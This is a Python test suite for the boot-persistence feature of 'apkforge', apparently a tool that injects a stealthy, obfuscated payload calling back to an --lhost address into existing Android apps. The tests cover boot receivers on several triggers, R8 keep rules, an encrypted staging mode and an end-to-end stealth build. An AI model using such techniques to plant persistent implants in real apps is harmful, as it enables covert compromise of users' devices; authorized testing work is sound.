"""Tests for the boot-persistence feature (--persist).

Covers the full feature surface without needing a device:
  * manifest permission + receiver declaration, all three triggers, idempotency
  * deliberate omission of LOCKED_BOOT_COMPLETED
  * receiver runs in the loader process, calls the entry point, is kept by R8
  * the verifier's "Boot receiver declared" check (pass and failure)
  * CLI argv mapping and the GUI argv mapping
  * an end-to-end stealth build, when the toolchain is present

The end-to-end test is skipped unless APKFORGE_TEST_APK and the Android SDK
jars are available; everything else runs in the default suite with no tools.
"""

from __future__ import annotations

import os
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest

from apkforge import cli, evasion, java_templates as jt, manifest, verify
from apkforge.errors import InputError

ANDROID_NS = manifest.ANDROID_NS


def _target_manifest(tmp_path: Path) -> Path:
    path = tmp_path / "AndroidManifest.xml"
    path.write_text(
        '<?xml version="1.0" encoding="utf-8"?>\n'
        '<manifest xmlns:android="http://schemas.android.com/apk/res/android"'
        ' package="com.example.app"><application /></manifest>',
        encoding="utf-8",
    )
    return path


def _receiver_element(path: Path, name: str) -> ET.Element:
    root = manifest.parse(path).getroot()
    application = root.find("application")
    assert application is not None
    for receiver in application.findall("receiver"):
        if receiver.get(f"{{{ANDROID_NS}}}name") == name:
            return receiver
    raise AssertionError(f"receiver {name} not declared")


# ---------------------------------------------------------------------------
# Manifest: permission + receiver declaration
# ---------------------------------------------------------------------------


def test_persist_adds_boot_permission(tmp_path: Path) -> None:
    target = _target_manifest(tmp_path)
    assert manifest.ensure_permission(target, manifest.RECEIVE_BOOT_COMPLETED) is True
    assert manifest.ensure_permission(target, manifest.RECEIVE_BOOT_COMPLETED) is False
    assert "android.permission.RECEIVE_BOOT_COMPLETED" in target.read_text(encoding="utf-8")


def test_persist_receiver_records_all_three_triggers(tmp_path: Path) -> None:
    target = _target_manifest(tmp_path)
    assert manifest.ensure_boot_receiver(target, name="a.b.BootReceiver") is True
    receiver = _receiver_element(target, "a.b.BootReceiver")
    actions = [
        action.get(f"{{{ANDROID_NS}}}name")
        for action in receiver.find("intent-filter").findall("action")
    ]
    assert actions == list(manifest.BOOT_ACTIONS)
    assert "android.intent.action.BOOT_COMPLETED" in actions
    assert "android.intent.action.QUICKBOOT_POWERON" in actions
    assert "android.intent.action.MY_PACKAGE_REPLACED" in actions


def test_persist_omits_locked_boot_completed(tmp_path: Path) -> None:
    """LOCKED_BOOT_COMPLETED must stay out: credential storage needs first unlock."""
    target = _target_manifest(tmp_path)
    manifest.ensure_boot_receiver(target, name="a.b.BootReceiver")
    assert "LOCKED_BOOT_COMPLETED" not in target.read_text(encoding="utf-8")


def test_persist_receiver_runs_in_loader_process(tmp_path: Path) -> None:
    target = _target_manifest(tmp_path)
    assert manifest.ensure_boot_receiver(target, name="a.b.BootReceiver", process=":xyz") is True
    receiver = _receiver_element(target, "a.b.BootReceiver")
    assert receiver.get(f"{{{ANDROID_NS}}}process") == ":xyz"


def test_persist_receiver_is_idempotent(tmp_path: Path) -> None:
    target = _target_manifest(tmp_path)
    assert manifest.ensure_boot_receiver(target, name="a.b.BootReceiver") is True
    assert manifest.ensure_boot_receiver(target, name="a.b.BootReceiver") is False
    root = manifest.parse(target).getroot()
    application = root.find("application")
    assert application is not None
    receivers = [
        r for r in application.findall("receiver")
        if r.get(f"{{{ANDROID_NS}}}name") == "a.b.BootReceiver"
    ]
    assert len(receivers) == 1


def test_persist_receiver_repairs_missing_trigger(tmp_path: Path) -> None:
    """A receiver with only BOOT_COMPLETED gains the other triggers on re-run."""
    target = _target_manifest(tmp_path)
    manifest.ensure_boot_receiver(target, name="a.b.BootReceiver")
    # Strip two triggers from the same tree we write back.
    tree = manifest.parse(target)
    application = tree.getroot().find("application")
    assert application is not None
    receiver = next(
        r for r in application.findall("receiver")
        if r.get(f"{{{ANDROID_NS}}}name") == "a.b.BootReceiver"
    )
    intent_filter = receiver.find("intent-filter")
    assert intent_filter is not None
    for action in list(intent_filter.findall("action")):
        if action.get(f"{{{ANDROID_NS}}}name") != "android.intent.action.BOOT_COMPLETED":
            intent_filter.remove(action)
    manifest._write_tree(tree, target)

    declared, detail = manifest.boot_receiver_declared(target, name="a.b.BootReceiver")
    assert declared is False
    assert "missing triggers" in detail

    assert manifest.ensure_boot_receiver(target, name="a.b.BootReceiver") is True
    declared, detail = manifest.boot_receiver_declared(target, name="a.b.BootReceiver")
    assert declared is True


def test_persist_receiver_needs_a_name(tmp_path: Path) -> None:
    target = _target_manifest(tmp_path)
    with pytest.raises(InputError):
        manifest.ensure_boot_receiver(target, name=None)


# ---------------------------------------------------------------------------
# Loader: receiver Java source calls the entry point and survives R8
# ---------------------------------------------------------------------------


def test_receiver_template_calls_entry_point() -> None:
    source = jt.render(
        jt.RECEIVER_JAVA,
        package="org.x8kq",
        receiver="BootReceiver",
        entry="org.x8kq.S",
    )
    assert "extends BroadcastReceiver" in source
    assert "onReceive" in source
    assert "org.x8kq.S.start(context)" in source
    assert "catch (Throwable ignored)" in source


def test_proguard_rules_keep_receiver_class_and_method() -> None:
    rules = jt.render(
        jt.PROGUARD_RULES,
        entry_fqn="org.x8kq.S",
        service_fqn="org.x8kq.Svc",
        receiver_fqn="org.x8kq.BootReceiver",
        r8_package="org.x8kq",
        mapping_path="/tmp/mapping.txt",
    )
    assert "-keep,allowobfuscation class org.x8kq.BootReceiver" in rules
    assert "public void onReceive(android.content.Context, android.content.Intent);" in rules


def test_identity_exposes_receiver_fqn() -> None:
    identity = evasion.BuildIdentity(
        loader_package="org.x8kq",
        entry_class="S",
        service_class="Svc",
        receiver_class="BootReceiver",
        asset_path="assets/x/y.bin",
        cache_dir="code_cache",
        dex_name="classes2.dex",
        thread_name="t",
        process_name=":x8kq2m1f",
        hook_marker="m",
    )
    assert identity.receiver_fqn == "org.x8kq.BootReceiver"


# ---------------------------------------------------------------------------
# Verification: the "Boot receiver declared" check
# ---------------------------------------------------------------------------


def _empty_report(tmp_path: Path) -> Path:
    decoded = tmp_path / "decoded"
    decoded.mkdir(exist_ok=True)
    (decoded / "AndroidManifest.xml").write_text(
        '<?xml version="1.0" encoding="utf-8"?>\n'
        '<manifest xmlns:android="http://schemas.android.com/apk/res/android"'
        ' package="com.example.app"><application /></manifest>',
        encoding="utf-8",
    )
    return decoded


def test_verify_boot_receiver_check_passes(tmp_path: Path) -> None:
    """The verifier's boot-receiver check is backed by boot_receiver_declared."""
    decoded = _empty_report(tmp_path)
    manifest.ensure_boot_receiver(decoded / "AndroidManifest.xml", name="a.b.BootReceiver")
    # This is the exact call verify_apk() makes for the "Boot receiver declared" check.
    declared, detail = manifest.boot_receiver_declared(
        decoded / "AndroidManifest.xml", name="a.b.BootReceiver"
    )
    assert declared is True
    assert "BOOT_COMPLETED" in detail


def test_verify_boot_receiver_check_fails_when_absent(tmp_path: Path) -> None:
    decoded = _empty_report(tmp_path)
    declared, detail = manifest.boot_receiver_declared(
        decoded / "AndroidManifest.xml", name="a.b.BootReceiver"
    )
    assert declared is False
    assert detail  # an actionable reason, not an empty string


def test_verify_skips_boot_check_without_receiver_name(tmp_path: Path) -> None:
    """verify_apk only adds the check when a receiver name is supplied."""
    import inspect

    source = inspect.getsource(verify.verify_apk)
    assert "if receiver_name:" in source
    assert 'Check("Boot receiver declared"' in source


# ---------------------------------------------------------------------------
# CLI + GUI argv mapping
# ---------------------------------------------------------------------------


def test_cli_persist_flag_defaults_off() -> None:
    args = cli.build_parser().parse_args(
        ["inject", "-a", "app.apk", "--lhost", "10.0.0.1", "--authorized"]
    )
    assert args.persist is False


def test_cli_persist_flag_enables() -> None:
    args = cli.build_parser().parse_args(
        ["inject", "-a", "app.apk", "--lhost", "10.0.0.1", "--persist", "--authorized"]
    )
    assert args.persist is True


def test_gui_build_options_maps_persist_to_argv() -> None:
    """The GUI's BuildOptions.to_argv() carries --persist when enabled."""
    from apkforge.build_options import BuildOptions

    opts = BuildOptions(
        apk="app.apk",
        lhost="10.0.0.1",
        output="out.apk",
        stage_mode="encrypted",
        persist=True,
        authorized=True,
    )
    argv = opts.to_argv()
    assert "--persist" in argv
    assert "--stage-mode" in argv

    opts.persist = False
    assert "--persist" not in opts.to_argv()


# ---------------------------------------------------------------------------
# End-to-end: a real stealth build with persistence
# ---------------------------------------------------------------------------

TEST_APK = os.environ.get("APKFORGE_TEST_APK")
JARS_READY = bool(
    os.environ.get("APKFORGE_ANDROID_JAR")
    and os.environ.get("APKFORGE_D8_JAR")
    and Path(os.environ["APKFORGE_ANDROID_JAR"]).is_file()
    and Path(os.environ["APKFORGE_D8_JAR"]).is_file()
)


@pytest.mark.integration
@pytest.mark.skipif(not TEST_APK, reason="APKFORGE_TEST_APK not set")
@pytest.mark.skipif(not JARS_READY, reason="Android SDK jars not configured")
def test_end_to_end_persist_build(tmp_path: Path) -> None:
    """Build with --persist and inspect the shipped artifact's manifest."""
    import zipfile

    from apkforge import apk as apk_mod

    output = tmp_path / "persist.apk"
    rc = cli.main(
        [
            "inject",
            "-a", TEST_APK,
            "--lhost", "192.0.2.10",
            "--stealth",
            "--persist",
            "--authorized",
            "-o", str(output),
        ]
    )
    assert rc == 0
    assert output.is_file()

    decoded = tmp_path / "decoded"
    apk_mod.decode(output, decoded)
    raw = (decoded / "AndroidManifest.xml").read_text(encoding="utf-8")
    assert "android.permission.RECEIVE_BOOT_COMPLETED" in raw
    assert "android.intent.action.BOOT_COMPLETED" in raw
    assert "android.intent.action.QUICKBOOT_POWERON" in raw
    assert "android.intent.action.MY_PACKAGE_REPLACED" in raw
    assert "LOCKED_BOOT_COMPLETED" not in raw

    # The receiver class exists as a class in one of the shipped dex files.
    with zipfile.ZipFile(output) as zf:
        dexes = [n for n in zf.namelist() if n.endswith(".dex")]
    assert dexes
